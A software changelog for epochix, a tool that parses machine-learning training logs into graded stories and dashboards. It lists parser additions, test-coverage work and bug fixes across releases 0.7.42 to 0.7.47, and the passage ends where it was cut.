# Changelog

All notable changes to **epochix** are documented here.

The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/)
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

---

## [Unreleased]

### Added

- **`epochix run --json` says what a run came to.** The document held a grade
  and a sentence. It now has the latest and the best value with their epochs,
  which way the metric is better, whether the run diverged, the error it died
  on, the warnings still standing and the last value of every metric, for a
  sweep, a CI job or a coding agent to act on. A field the log gives no answer
  for is `null`.
- **A jump in the loss is warned about, even when it is not a divergence.** The
  only jump Epochix spoke of was tenfold. A run whose loss went from 0.25 to
  2.43 in one epoch, because its learning rate was wrong for that epoch, got
  no warning at all. A training or validation loss more than 1.5 times the
  highest of the 5 readings before it now raises `loss_spike`, with both
  values, in all three languages, in the dashboard, the reports and VS Code.
  It is withdrawn once the loss is back where it was. A loss that swings from
  one reading to the next as a matter of course raises none; over every
  steady loss in the recorded logs, the largest ordinary rise is 1.27 times.
- **A message when a run ends or goes wrong.** `epochix run --notify <url>`
  posts to a Slack or Discord webhook, an ntfy topic, or any address that
  takes JSON: when the run ends, with its grade; when a live run diverges, as
  it happens; when it stops on an error; and when nothing new has reached its
  log for 30 minutes (`--notify-quiet`). It is off unless the flag is given,
  and sends the run's name, grade and sentence, never a line of the log.

### Fixed

- **Several logs can be read at once.** `run --json` and `run --headless`
  started a web server nobody had asked for, so of five started together four
  stopped on "Port 7860 is already in use", and one beside an open dashboard
  did too. A log file with no browser to open is now read without a server. A
  run piped into `--json` keeps its live dashboard, and is read without one
  when the port is taken; it used to exit, which closed the pipe on the
  training writing to it.
- **`--no-llm` does what it says.** It changed a setting nothing read, so with
  `EPOCHIX_LLM_ENABLED=true` a log no parser could read was sent to the model
  all the same.

## [0.7.47] — 2026-12-20

### Fixed

- **A diverged Detectron2 run says so.** A real run on a GPU
  (`detectron2_gpu_real.log`) had its loss become NaN at iteration 992, and
  Detectron2 stopped with `loss_dict = {'loss_cls': np.float64(nan), ...}`.
  NaN was looked for only as `name: nan`, so the run was told as finished,
  graded B+. A printed dict's quoted name and a wrapped number such as
  `np.float64(nan)` are now read too, the iteration is taken from
  Detectron2's error (its logger prints it before the last row, which said
  979), and a metric the engine does not know is named in the sentence
  (`loss cls`), not "custom". Both engines.
- **A run whose log ends in a crash no longer ends on "Training completed."**
  That milestone was added wherever a log ended, so the run above, and
  `interrupted.log`'s `KeyboardInterrupt`, were both told as completed. A log
  whose last Python traceback no reading followed now ends on
  `training_stopped`: "Training stopped on an error: FloatingPointError." The
  dashboard's last card says "Training stopped", and the reports carry it.
  Detectron2's own caught traceback, printed before its last row, is not
  taken for the stop. Both engines, all three languages.

## [0.7.46] — 2026-12-19

### Added

- **Detectron2's logs are read.** The fallback parser picked up the losses
  but no iteration, and listed `eta`, `time` and `max_mem` as metrics. A new
  parser reads the `iter: N  total_loss: …` rows, told by iteration, and each
  evaluation's `copypaste:` rows: the boxes' `AP` and `AP50` as `mAP` and
  `mAP50`, the others under their own names (`bbox/AP75`). Both the console
  and the run's `output/log.txt` are read, each recorded from the same run (a
  RetinaNet on Detectron2's 100-image COCO sample, on a CPU). An evaluation
  does not say at which iteration it ran; it is told at the last one the log
  stated, up to 20 short. A GPU's rows add `max_mem`, which no recording here
  has (#298). Both engines.
- **MLX-LM's training table is read**: the training and the validation loss,
  by iteration. The documentation described its layout as `Iter 10: Train
  loss …`; MLX-LM 0.32.2 really prints a table, coloured even when redirected
  to a file, and that is what was recorded (on Linux, MLX's CPU build; a log
  from a Mac is still wanted, #297). The test loss after training is not read
  as a point of the run. Both engines. Neither format names an epoch, so an
  MLX-LM run in a VS Code terminal never opened the dashboard; the detector
  now knows both layouts.

### Fixed

- **A release can be run again for a version already on Open VSX.** The
  Marketplace step skipped a version it already had, and PyPI's retry skips
  existing files, but `ovsx publish` had no such flag, so re-running a
  release could only fail on "already published". v0.7.45's tag was moved
  after the release went out, and the run it started could not pass. The step
  now passes `--skip-duplicate`, and a test holds every publish step to
  tolerating its version (`tests/unit/test_release_rerun_workflow.py`).

## [0.7.45] — 2026-12-16

### Added

- **A metrics file is read: Ultralytics' `results.csv`.** A real one (a
  header row, then a row per epoch) was read as nothing: parser `universal`,
  task `custom`, "No metrics were recognised at all". A new parser reads a
  file by its header: the first line names an `epoch` column, and every cell
  of a row is a reading under its column's name; an empty cell is no reading,
  not a zero. Ultralytics' columns map to the names its console prints
  (`metrics/mAP50(B)` is `mAP50`), and the file is told as the console output
  of the same run is. Two runs' files were recorded with their console logs:
  every reading the console printed is in the file, to the digits it prints
  (21 readings over 3 epochs, 210 over 30), and the 30-epoch run ends on the
  same grade, phase, milestones and sentence from either. The file also holds
  what the console leaves out, the validation losses and each parameter
  group's learning rate, read under their own names. It does not state the
  run's length, so a short run's phase is placed by its improvement alone:
  the 3-epoch run is in Awakening from its file and Learning from its console.
  Both engines; in VS Code a file named `results.csv` has **Open with
  Epochix** in the explorer, and the open dialog lists CSV files.

- **Keras's and PyTorch Lightning's `CSVLogger` files are read, and
  recorded.** A Keras 2.15 run and a Lightning 1.9 run were each recorded with
  their `CSVLogger` beside the console, and the same test holds each file to
  its console: 60 readings for Keras to its four decimals, and Lightning's
  validation loss and accuracy to its three digits. Each run ends on the same
  metric, value, grade and phase from either. Keras's file counts epochs from
  0 where its console counts from 1, so a run is told one epoch lower from its
  file; and it keeps the float32 the console rounds, so a validation accuracy
  of 0.89999998 printed as 0.9000 crosses 90% one reading later. Lightning's
  file writes validation and training on separate rows with the other half
  empty, and reads as its console does.

- **The Hugging Face Trainer's `trainer_state.json` is read.** The Trainer
  keeps its own record of a run in every checkpoint, and
  `trainer.save_state()` writes it beside the output; its `log_history` holds
  the dicts the console prints. It was read as nothing: parser `universal`,
  task `custom`, no reading and no story. A new parser reads each entry of `log_history` as the Hugging Face
  parser reads a printed dict (the same code), and claims the rest of the
  file: how the run was set up, not how it went. A transformers 5 run was
  recorded with its console: every reading the console printed is in the
  file, to the four significant digits it prints, and the run ends on the
  same metric, grade, phase, milestones and sentence from either. Both
  engines; in VS Code a file named `trainer_state.json` has **Open with
  Epochix** in the explorer, and the open dialog lists JSON files.

- **The parser docs cover gradient boosting and scikit-learn's searches.**
  XGBoost, LightGBM, CatBoost and `GridSearchCV` were read with no word in
  `docs/parsers.md`. Each now has a section, its samples quoted from the
  recordings in the tests: how a split is told from an eval set's name, how
  CatBoost's unnamed metric is named, and which candidate a search is told
  by. Every section names its parser, and a test fails when a registered
  parser has none, or when a sample is not a line of the recording its
  section names.
- **The PDF report lists the run's milestones.** The HTML and Markdown
  reports have listed them since 0.7.41; the PDF never read them. A page
  after the phases now lists each one in the order it was reached, under
  when (`epoch 17`, `round 1`, `step 250`), in the run's language: Farsi
  drawn right to left like the rest of the report. A Farsi run on a machine
  that cannot draw Farsi gets an English report, and its milestones are
  written in English from what each one holds. Tested over every corpus log
  in English and a sample in French and Farsi.
- **The dashboard's coverage is measured.** Vitest measured two of its 33
  files, and CI never ran it. The frontend job now runs the suite under
  coverage over every file, holds a floor just under the first measurement
  (51.38% of statements), and lists what nothing executed, as the Python job
  does. The dashboard's entry point is at 0% (it runs only in the browser
  job, unmeasured) and the brain canvas at 1.3%; ROADMAP item 4 has the list.
- **The VS Code extension's coverage is measured.** Its tests run inside the
  extension host, which nothing measured. The extension job now measures
  them there, combines the tests' build and the extension's bundle by source
  line (c8 combined them wrongly), holds a floor of 95%, and lists what
  nothing executed. First measurement: 95.95% of lines. It found the panel's
  re-grade when `.epochix.yaml` changes, and every way the extension finds an
  installed epochix but one, never run in a test; both now are (below, and
  under Fixed). ROADMAP item 4 has the rest.
- **What the dashboard runs in a real browser is measured.** Vitest's jsdom
  has no canvas and never loads the dashboard's entry point, so `main.js`
  read 0% and the brain canvas 1.3%, though the browser job runs both. That
  job now records what Chromium runs of the dashboard's code (V8's own
  coverage, through the DevTools protocol), maps it to `frontend/src` through
  the build's source maps, adds it to Vitest's figure by source line, and
  publishes what neither runs, under a floor. First measurement:
  75.57% of statements (2,669 of 3,532), against Vitest's 51.39% alone;
  `main.js` 70.7%, the brain canvas 28.8%. Browser tests added since (a GIF
  export, comparing two runs, two runs whose logs print their models, one
  of them recurrent with attention, a hover over the learning curve) and
  the teardown deleted below bring it to 92.69% (3,181 of 3,432): every
  earlier browser test opened a log without a model summary, so the network
  panel was only ever drawn empty, and the floor is now 92%. A function Chromium ran from code
  it had compiled without counting its blocks is read as not run on that
  page: read as run, every line of it would have counted. What a page ran
  is taken before the test navigates the tab elsewhere, and a function
  counts as entered when a line of its body ran (v8-to-istanbul lists no
  anonymous function).
- **How VS Code finds an installed epochix is tested.** It tries the
  `epochix.sidecarPath` setting, `epochix` on PATH, a workspace interpreter,
  then `python -m epochix`; only the setting had ever run in a test. Each way
  now runs on the repository's own virtualenv, with PATH narrowed to what the
  case needs, and so does finding nothing. An unused `gradeRank` left over
  from the old milestones is gone from the extension's grader.

### Tests

- **The re-grade test no longer fails on macOS (issue 280).** The panel's
  test host loads the real dashboard, whose own `ready` arrives whenever it
  finishes loading, and on `ready` the panel sends the whole run again with its
  grades as they stand. On a Mac it arrived after the test removed
  `.epochix.yaml` and before that removal's re-grade, so the strict file's
  grades were read as the answer. The product was right: the correct re-grade
  followed. Only the test's own handshake now reaches the panel, as in
  `panelMessages.test.ts`. A late `ready` sent on Windows at that moment
  reproduced the failure exactly. A failure now prints a timeline of the
  file's events and the panel's posts.
- **A theme changed while the VS Code panel is open is tested.** Changing
  `epochix.theme` with a run open makes the panel send `themeChange`, which the
  dashboard applies without being reopened. Neither side had run it: the
  settings test checked only the theme the panel opens with. The panel's
  recording (`panelMessages.golden.json`) now pins the setting to light, then
  dark, and must hold one `themeChange` for each; the dashboard's bridge test
  replays it and must apply both.
- **The packaged-wheel job is measured.** The HTML export's inlining of the
  dashboard bundle runs only in CI's `packaged-assets` job, where the wheel's
  bundle is in place, and that job's Python was not measured, so the coverage
  summary listed it as never run. The job now runs under coverage and hands
  its data to the `coverage` job, which checks it arrived by name, as the
  integrations rows do. `test_coverage_workflow.py` holds every job run under
  `--cov` to being uploaded, waited for and combined.
- **The GIF metric menu's route is called.** `GET /api/export/{run}/gif/metrics`
  builds the dashboard's metric menu, and the coverage job listed it as never
  entered. A run read on three metrics must list the story's metric first and
  the rest in order, leave out a value read at no epoch, and offer only series
  the GIF route then draws (`test_architecture_and_gif_routes.py`).
- **A Lightning run that crashes is still written out and closed.** Lightning
  calls a callback's `on_exception`, not `on_train_end`, when a step raises,
  and `StoryCallback.on_exception` had never run. A real trainer whose
  `training_step` raises at its third epoch must leave the two finished
  epochs told and the run finished, in both integrations jobs (newest
  `lightning`, and `pytorch-lightning` 2.3.0).
- **Every Alembic downgrade, and the migrations' offline mode, now run.** No
  product command runs the migrations (the store builds its own tables), and
  the coverage job listed both downgrades with bodies and `env.py`'s offline
  mode as never entered. Each step down from head is now held to the tables
  the revision before it builds, head is reached again from base, and
  `upgrade head --sql` must write a `CREATE TABLE` for every table the store
  uses. All of them worked; a downgrade that keeps a table it should drop
  fails the test.
- **The dashboard's side of the VS Code protocol is replayed from the real
  panel.** `startVscodeBridge` had never run in a test. The extension's
  `panelMessages.test.ts` drives the real panel and engine over two logs (a
  terminal run watched from the start; a dashboard that loads after the run
  ended) and holds what they post to `panelMessages.golden.json`
  (`EPOCHIX_WRITE_PANEL_GOLDEN=1` writes it). `vscode-bridge.test.js` replays
  it through the bridge and checks the store against the messages: frames,
  metrics, layers, milestones, a warning withdrawn and raised again, the
  finished run and its grade bands; a repeated `init`, a message from another
  frame, and scrubs and commands sent back. It found the two fixes above.
  `vscode-bridge.js` goes from 40.3% to 90.8% of statements in Vitest.

### Removed

- **The dashboard's teardown code, which nothing called.** Seventeen panels
  and charts had an `unmount()`, the network canvas a `stop()` and the
  warning strip a `destroy()`, undoing what mounting set up. The dashboard
  never tears a panel down, so no page ran any of them; the browser coverage
  named them, and the only callers were two Vitest tests. They are gone,
  with the subscription handles and frame ids kept only for them.
- **Python 3.10.** epochix now needs Python 3.11 or newer (`requires-python
  = ">=3.11"`); pip on 3.10 keeps installing 0.7.44, the last release that
  runs there. CPython 3.10 reached its end of life in October 2026, and the
  fixes for 78 open advisories against what epochix installs — 43 in Pillow,
  a core dependency, and 35 in filelock — exist only in releases that need
  3.11: Pillow 13.0.0 and filelock 4.1.1. On 3.10 the lock had to keep
  Pillow 12.3.0 and filelock 4.1.0. CI's test matrix, the macOS and
  newest-dependency runs, and the integrations floor now start at 3.11.

### Fixed

- **The AI-model fallback waits for a local model to load.** A run's first
  block of unreadable lines is the model's first call, which loads it. With
  Ollama just started, an 8B model did not answer within the 30 seconds the call
  allowed, and that block's metrics were dropped with only a logged warning.
  The Ollama call now waits up to 300 seconds. The fallback's test against a
  real model, which no CI job runs, now says so and names `EPOCHIX_LLM_MODEL`.
- **The PDF's best is the graded metric's best.** A story that starts on a
  training loss and moves to a validation accuracy carries frames of both, and
  the cover's best was taken over all of them: 16 corpus logs (Hugging Face,
  MMEngine, timm, YOLO and others) stated a loss such as 1.925 as the run's
  "best val_accuracy", with the gap "since best" measured from it, and the
  epoch table listed the loss readings under the accuracy's heading with a
  change measured across the switch. The best now comes from the frames on the
  metric the run was graded on (`told_on`), and a reading of the earlier
  metric names it ("1.925 (train_loss)").
- **Comparisons and PDFs no longer rank a metric with no known direction.**
  Where neither the name nor `.epochix.yaml` says whether higher or lower is
  better, the higher of two runs "finished ahead", a falling run was "past its
  peak", and the PDF named a learning rate's or an epoch time's largest
  reading its "best". The comparison now says nothing ranks the runs and
  gives each one's final value (in English, French and Farsi); its table, the
  PDF's cover and its final-metrics table show no best. A `lower_better`
  entry or bands in `.epochix.yaml` give the metric its direction, as they
  already did for its grade (`grade.metric_direction`;
  `tests/integration/test_reports_judge_the_graded_metric.py`).
- **A metric with no known direction is told, and no longer judged.** When
  neither its name nor `.epochix.yaml` says whether a metric is better higher
  or lower, the grade already stood aside, but the story read it as higher is
  better: a falling metric was "worse than the best of 185.0000 at epoch 1",
  a rising one reached its "Mastering phase", and the one recorded log told
  on such a metric (`catboost_real_flat_auc.log`) had a "New best" milestone.
  In both engines each reading is now told as its value and its change since
  the one before, followed by a sentence saying no reading is called better
  or worse and where the direction can be set (in English, French and Farsi);
  no best, threshold, improvement, stall or past-peak is read from it, and
  its phase does not advance on improvement. Bands set for the metric in
  `.epochix.yaml` give it a direction by their order, as they already did for
  its grade (`tests/unit/test_undirected_story.py`).
- **A metric the caller names is told, and is not given its task's
  direction.** `parse(..., primary_metric=)`, `StoryCallback` and
  `LiveReporter` take the name of the metric a run is told by. A name epochix
  does not know (`val_pearson`) was turned into `custom`, which no reading is
  filed under, so the run was told nothing at all, while the same log with no
  name was told on that metric. And a name with no known direction took the
  task's: a reinforcement run named `ep_len_mean` was graded F for episodes
  that got shorter, which is the goal in some environments and failure in
  others. The name is now kept as the readings are filed, and a direction
  comes from the name or the project's `.epochix.yaml`, never the task; with
  neither, the run is not graded on its improvement, as a run with no task
  already was. `is_lower_better`, which nothing else called, and its
  extension copy `taskLowerBetter` are gone
  (`tests/unit/test_named_story_metric.py`).
- **A log opened in VS Code without the Python engine is shown as finished.**
  The file is read while the panel's dashboard is still loading, and the
  run's end went out before the dashboard said it was ready: opening the
  demo posted `warning, warning, warning, complete, init`, and `init` does not
  carry the end. The dashboard held the run as live, with no final grade or
  summary. The panel now keeps the run's end and sends it after every `init`
  (`DashboardPanel._complete`), which also covers a dashboard reloaded after
  a watched run ends.
- **The learning curve's grade lines survive a reload in VS Code.** The bands
  a letter was graded on were read only from live frames, so a dashboard
  that loaded after the run had frames (an opened log, a reload) drew the
  curve without them; `init` carries the same frames, and they are read there
  too.
- **A detection run's Engineer charts draw only what its log printed.** The
  loss chart drew box + cls + dfl summed as "train loss", and the chart
  titled "Overfitting gap (val − train)" drew precision − recall: neither is
  a number Ultralytics prints, and precision − recall measures no gap. Both
  fallbacks date from the dashboard's first detection support. The loss chart
  now draws the three components, and the gap chart, with no train and val
  loss to compare, says so in its title. A test reads a recorded Ultralytics
  run's own rows.
- **The landing page's Compare bar shows only once two runs are ticked.**
  Its `display: flex` outranked the `hidden` attribute, so every landing
  page with runs showed "0 selected" and a Compare button that did nothing.
  Found by a new browser test that ticks two runs and follows the bar; the
  same test, and another that exports a GIF, picks a metric and sees an
  export fail, drive what no browser test had.
- **MMEngine's iteration-counted runs are read.** A run with
  `train_cfg=dict(by_epoch=False, ...)` prints `Iter(train) [ 60/320]`
  rows instead of `Epoch(train)`, and was read by nothing: `epochix check`
  found no metric at all. It is now told by iteration, its validation
  result at the count the checkpoint line before it states (`Saving
  checkpoint at 64 iterations`) or else at the last training row, and its
  `Iter(test)` rows, the finished model evaluated, are not told. Recorded
  from MMEngine's own example (`mmengine_iter_real.log`), in both engines.
  So is an epoch-counted run's `runner.test()`: its `Epoch(test)` rows were
  left to the other parsers and are now claimed unread
  (`mmengine_real.log`, recorded again with the test loop).
- **VS Code: closing the dashboard takes its run's grade out of the status
  bar.** The pill showed the open run's grade and story line, and kept them
  after the panel closed: `StatusBar.clear()`, documented since 0.3.0 as
  called when the dashboard closes, was called by nothing. The extension's
  coverage found it never entered; the panel now calls it as it closes, and a
  test opens a run, closes it and reads the pill.
- **VS Code: the page for a missing dashboard bundle gives commands that
  run.** A checkout whose webview had not been built showed `cd frontend &&
  npm run build:webview`, which Windows PowerShell 5.1 rejects, and which
  skipped installing the frontend's packages. It now lists two commands, one
  per line, run from the repository's root; the extension's CI jobs build the
  bundle by running exactly those, and the page itself is drawn in a test.
- **VS Code: a run too long to re-read says so when `.epochix.yaml`
  changes.** The panel keeps up to 32 MB of a run's text to re-grade it when
  the thresholds file changes. Past that it keeps none, and it read a run
  with no text kept as no run at all: editing the file did nothing, and the
  status bar never said the new thresholds apply from the next run. The
  panel's re-grade had never run in a test (the extension's coverage found
  it never entered); a second test host now opens a folder of its own and
  drives it, writing the file into that folder beside a finished run (and
  removing it again), a run still going, and one too long to keep.
- **Lightning's console is read for the training loss the run logged, not
  its progress bar's running one.** Lightning 1.x puts its own `loss=` on the
  bar, a mean of the last batches' losses, and a recorded run's bar carried
  it before the logged `train_loss=`. Both mean the training loss, the first
  was kept, and every epoch after the first was told with a training loss
  its `CSVLogger` file did not hold (0.495 at the last epoch, where the run
  logged 0.503). Beside a logged training loss the bar's own is now left
  out; alone, it is still read. Both engines.

- **Lightning's console tells each epoch's validation and training metrics
  together.** Lightning draws a finished epoch's bar three times: when
  training is done, after validation, and once the epoch's training metrics
  are logged. A line of a captured log is read in its final state, and in the
  recorded 1.9 run every line ended on the middle drawing: that epoch's
  validation beside the epoch before's training loss. Its eight epochs were
  told with validation and training loss one epoch apart, and as epochs 0 to
  7 where the same parser told the recorded seq2seq demo from 1. Every
  drawing of the finished bar in a line is read now, and the validation bar
  between them: validation run under epoch N's bar is told as epoch N+1, the
  training metrics when the bar shows them changed. Each epoch is told once,
  one frame an epoch as before. The recording now reads as its `CSVLogger`
  file does, every value at the file's epoch plus one, its training loss
  included; its story, grade and phase are unchanged and fall one epoch
  later. The demo is told exactly as before. A run whose validation values
  repeat (the demo's 1.050 and 0.822, two epochs running) still has both
  told, and Lightning's stop notice, which states the run's length, is read
  before the last epoch's readings on its line. Both engines.

- **timm's `train.py` is read with its epochs, and its validation as
  validation.** A recorded run (timm 1.0.31, ResNet-18 on scikit-learn's
  digits, 4 epochs) was told with no epoch at all, "accuracy 73.3% at epoch
  ?" in every sentence, its validation loss filed as the training loss and
  its validation top-1 as training accuracy. timm's script grew out of the
  PyTorch ImageNet example and keeps its meters with a colon after each
  name, and the parser that reads the example now reads timm's rows too: the
  epoch and batch from `Train: 0 [ 10/31 ( 35%)]`, the batch loss and the
  learning rate, and each `Test: loss: … top1: … top5: …` as the validation
  result at the number of epochs finished, `top1` and `top5` as the
  percentages they are. The run is told epoch by epoch on validation
  accuracy, 10% to 73.3%, graded B-. Both engines.

- **MMEngine is read, with its epochs.** A recorded run of MMEngine 0.10.7's
  own getting-started example was told with no epoch ("at epoch ?" in every
  sentence), with `eta`, `memory`, `time` and `data_time` as metrics, and
  with the date in `Exp name: 20261207_…` as a metric called `name`. A new
  parser, `mmengine`, reads the lines its logger stamps: each
  `Epoch(train) [1][10/32]` row's loss and learning rate at its place in the
  epoch, and each `Epoch(val)` result as validation at the number of epochs
  finished; the timers and memory are not read, and the rest of what the
  logger stamps is claimed. The run is told epoch by epoch on validation
  accuracy, 92.0% to 96.7%. Iteration-counted loops (`Iter(train)`) and test
  passes are not recorded and are read as before. Both engines.

- **A validation metric spelt with a prefix no table lists stays a
  validation metric.** `val_top1` was training accuracy, and `val_roc_auc`,
  `test_r2_score` and `eval_mean_absolute_error` training AUC, R² and MAE:
  a held-out prefix kept its split only when the table listed that exact
  spelling with it, and 90 spellings of split metrics were missing. The split
  is now the metric's: a held-out prefix on any name of a metric that has a
  validation form lands on that form. No log in the corpus was told
  differently. Both engines.

- **VS Code stores an accuracy printed as a percentage as a fraction, as
  Python does.** Python's normalizer keeps a reading of a metric measured in
  percent (accuracy, precision, mAP, …) above 1 as a fraction: `top1:
  10.0000` is 0.10. The extension's engine had no such step, so the same
  reading was 10, graded A+ and called "polishing", where Python graded it
  F; `val_accuracy: 55.0` never crossed a threshold in VS Code. Found when a
  timm log went quiet before its parser was chosen and both engines read it
  with the universal parser. The percentage metrics are generated from
  Python's table.

- **A GitHub release carries one SBOM.** The SBOM action also uploaded its
  own copy, `sbom-vX.cyclonedx.json`, whenever the release already existed
  because the VS Code workflow had attached the `.vsix` first: 0.7.40 and
  0.7.44 carry two SBOMs, 0.7.41–0.7.43 one. Only `sbom.cyclonedx.json`, the
  file checked for components, is attached now.

## [0.7.44] — 2026-12-05

### Added

- **Try Epochix in a browser, with nothing to install.** epochix.dev/try/
  takes a pasted or opened log, or one of the three recorded demos, and shows
  its grade, phase, story sentence and learning curve. The page runs the VS
  Code extension's own engine, bundled from its sources when the docs are
  built, and its bundle is tested against every log in the corpus. The log
  never leaves the browser: the page's security policy allows no connection
  and a browser test fails on any request after load. A log that tells nothing
  gets the explanation `epochix check` gives, which now comes from one table
  (`check_advice.py`) for both.

- **What a quiet live stream is told is held the same in both engines.**
  `pauses.golden.json` records the Python pipeline gone quiet once after each
  line of every corpus log's sniff window, 3,778 pauses in all. Each pause
  records:
  - the parser the idle sniff chose;
  - the frames told by then;
  - the story at the end.

  The extension replays every pause (`pausesGolden.test.ts`). Recorded from
  the Python of #150 and #152, it fails the extension before either was
  ported, and fails #150's own port (`design/one-engine-spike.md`). Recording
  it runs the pipeline thousands of times, so whether it is current is a CI
  job of its own (`pause-golden`).

- **A Stable-Baselines3 run is told, as reinforcement learning.** Two real
  runs on CartPole (`tests/fixtures/logs/sb3_ppo_real.log`, PPO, and
  `sb3_dqn_real.log`, DQN with the RL Zoo's settings) were read as nothing:
  parser `universal`, task `custom`, no frames. A new parser reads SB3's
  table, one frame a table, every row under its section's name
  (`rollout/ep_rew_mean`). A table with `time/iterations` counts by
  iteration, not epoch — PPO runs ten epochs over each rollout — and one
  without (DQN, SAC, TD3) by step. The `time/` section and `train/n_updates`
  are not charted. The run is a new task, `reinforcement`, told by the mean
  episode reward: pinned higher-is-better, graded on its rise from the first
  reading (what an episode can pay is the environment's, and no log states
  it), and placed in a phase by that rise, as PSNR is. The PPO run goes 21.2
  to 395 and ends in Polishing; the DQN run 25.8 to 249, with its dip from
  136 to 108 told as below its best. Its sentences, in three languages, name
  the reward, the counter and the change, and state the rise each phase
  guarantees; a flat reward is told so without the general "setup problem"
  and "check the data pipeline and the label mapping", which an agent has
  neither of. The episode length is read and given no direction: longer is
  better in CartPole and worse in MountainCar. A `reinforcement` entry in
  `.epochix.yaml` grades the reward on a project's own bands. Both engines;
  in VS Code a PPO run in a watched terminal now opens the dashboard at its
  first table. An `EvalCallback`'s `eval/` section has not been recorded,
  and the story is not told by it.

### Removed

- **The learning meter, which was never on the dashboard.** `SkillsPanel`
  mounted it on `#learning-meter`, and no page has had that element since the
  dashboard's first commit. Earlier entries here announced it and fixed it;
  no user could have seen it. Its reading is already shown by the live
  metrics card and the grade card, and its fill, for anything but an
  accuracy, was the reading's place in the range seen so far: a full tube
  for a run that had barely moved. A test now fails on any element the
  dashboard's code looks up by id that the page does not have.

### Fixed

- **The Engineer panel calls no reading best where the metric's name does not
  say which way is better.** Its chart starred the highest reading of the
  story's metric and its stats table named a best reading for every metric:
  CatBoost's unnamed eval metric (`val_metric`), the learning rate, `eta` and
  `epoch_time` all had their highest value called best. Both now read the
  direction as the engine does, and where the name says nothing the chart
  draws no star and the table's best and epoch read "—". A metric the engine
  pins keeps its star: `val_score` reads as a score, higher is better.

- **A live LoRA run that pauses in its setup is still told as LoRA training.**
  When a live stream goes quiet before the sniff window fills, the parser is
  chosen on what has arrived. Since #152 the universal parser is chosen only
  for a known name or a reading tied to an epoch or step. The epoch could
  come from an earlier line:
  - kohya prints "epoch 1/10", then log lines ending in their source file, so
    "… train_util.py:693" read as `py` 693 at epoch 1. A recorded run gone
    quiet there was told as 284 frames of a metric named `py`, where there
    are 113 of `train_loss`.
  - A diffusers script's "Num batches each epoch = 12" set epoch 12, and its
    "Total optimization steps = 120" then read as `steps` at that epoch: 242
    frames, the first named `index`, where there are 120.

  A reading now counts only when its own line prints the counter. Both
  engines.
- **VS Code tells every reading of the story's metric, each under its own
  line.** The universal parser holds a name it does not know until it is
  seen again, then returns the held reading with the current one. The
  extension built one frame per line, from the last reading, so a loop
  printing its own score with no epoch lost its first reading and took its
  baseline from the second. Python tells both. Every frame was also given the
  seq of the line being read, so frames replayed after warm-up shared one seq,
  and the dashboard's store drops a repeated seq. A frame now takes its
  reading's own line, as in Python. This is why #150's port told one frame
  fewer than its Python on a paused Lightning preamble.
- **A run's first reading is not told how it changed.** It has no reading
  before it, and was given a change of 0: "Epoch 0: accuracy 20.4%, a change
  of 0 points since the previous reading." So were the first readings of a
  metric the story moves to. Each phase has one variant that quotes the
  change, and such a reading is now told by one of the others, in all three
  languages and both engines. Told over the corpus in three languages and
  every variant, 130 such sentences change, 75 of them on a run's first
  reading; every other sentence reads as it did.
- **VS Code tells a run in the same sentences as every other surface.**
  Nothing compared the two engines' sentences, and told under the same run
  id they differed in 4,194 of the corpus's 4,206 frames. The variant of a
  sentence was picked from the run id by an MD5-seeded `random.Random` in
  Python and a djb2 hash in the extension; Python now uses the extension's
  hash, so a run told again here may read in another of its variants. With
  that alike, the rest was the extension's: an exact half was rounded up
  ("73.3%" for Python's "73.2%", nine frames), a run's first reading was
  measured from zero ("+7.8 points" compared with a reading that never was),
  the learning-rate warning was never raised (23 in nine logs, in each
  language), and two warnings of one frame came in the other order. Every
  corpus log, in every language and under run ids that reach every variant,
  is now told by both engines word for word, and a test holds them to it
  (`stories.golden.json`).
- **A rising PSNR or inception score is no longer told it made no progress.**
  The phase read every higher-is-better metric as a share of the way to 1.0,
  the top of an accuracy's scale. PSNR (in decibels) and the inception score
  start above 1, so that share was negative and clamped to nothing: every
  frame was placed in Awakening, and a GENERATIVE run whose PSNR climbed 20 to
  32 was told "No meaningful progress yet … This usually points to a setup
  problem", beside an A graded on that same climb. Neither metric has an ideal
  to take a share of, so their improvement is now measured from the first
  reading, as the improvement grade measures it: the clock still advances the
  run when its length is known, and each phase still needs its share of
  improvement (PSNR 20 to 32 is up 60%, and ends in Understanding). The stall
  is measured the same way, so a PSNR that stays within 3% of its first
  reading is still told it has barely moved. Scores on 0–1 and errors are
  placed exactly as before. Both engines. No log in the corpus is told by
  either metric, so none of their phases or letters change.

## [0.7.43] — 2026-11-23

### Fixed

- **A plateau's wobble is no longer told as a slip.** "Past its best" fired on
  any reading more than 1% below the best, and the story says more than that:
  "performance has slipped … the later rounds are moving away from the best
  result", then "keep the checkpoint … use early stopping". A real XGBoost run
  converged on 0.149 and went 0.1491, 0.1508, 0.1500. At the middle reading,
  one round after its best, it was told all of that beside an A+, and the
  story switched off again at the next round. A run is now past its best once
  three readings in a row have been more than 1% worse, and the sentences
  say so instead of claiming a direction. One reading that far off is said as
  just that ("more than 1% off the best of …"), in all three languages and
  both engines. The phase stories, which say a reading is within 1% of the
  best, are no longer told for one that is not. No letter, phase or metric of
  any log in the corpus changes.

## [0.7.42] — 2026-11-23

### Added

- **A kohya-ss LoRA run is told.** A real `sdxl_train_network.py` run
  (sd-scripts v0.9.1, `tests/fixtures/logs/kohya_lora_real.log`) draws one bar
  described `steps` that carries only `avr_loss`, the training loss averaged
  over the last epoch's batches. The step-bar parser read it as it was, but
  `avr_loss` was a custom metric whose direction nothing pinned. It is now
  read as the training loss, and the run is told by step from 113 readings
  over 120 steps. It is not given a letter. Read as any other loss it was
  graded A, while its story said "performance has slipped … use early
  stopping" on 99 of its 113 frames, and neither was true. Through the first
  epoch `avr_loss` averages the batches so far, and the first reading was one
  batch's loss (0.0304, where the next eleven lay between 0.003 and 0.011):
  the A was that batch being averaged away. "Slipped" measured each reading
  against the luckiest window. The ten end-of-epoch values, which share no
  batch, show no trend. A metric known to be a running average over
  overlapping batches now gets no letter and no claim set against another
  reading, with grade note `running_mean` and a sentence saying why, in all
  three languages and both engines. Every reading is still charted.
  In a VS Code terminal the run never opened the dashboard: nothing kohya
  prints was a training signal (its `epoch 1/10` is lower-case and holds no
  loss), so it scored 0.15 against 0.45. A step bar carrying a value is now
  one.

### Fixed

- **A run without epochs is told in what it counts.** A boosting round, an
  `iter N` row, a `step N` row and a LoRA trainer's step bar fill the slot an
  epoch fills, and every sentence called it an epoch: nanoGPT's step 2000 was
  told as "Epoch 2000", a CatBoost run's round 59 as "Epoch 59", the LoRA
  run's step 120 as "at epoch 120", and `epochix check` printed "epochs seen
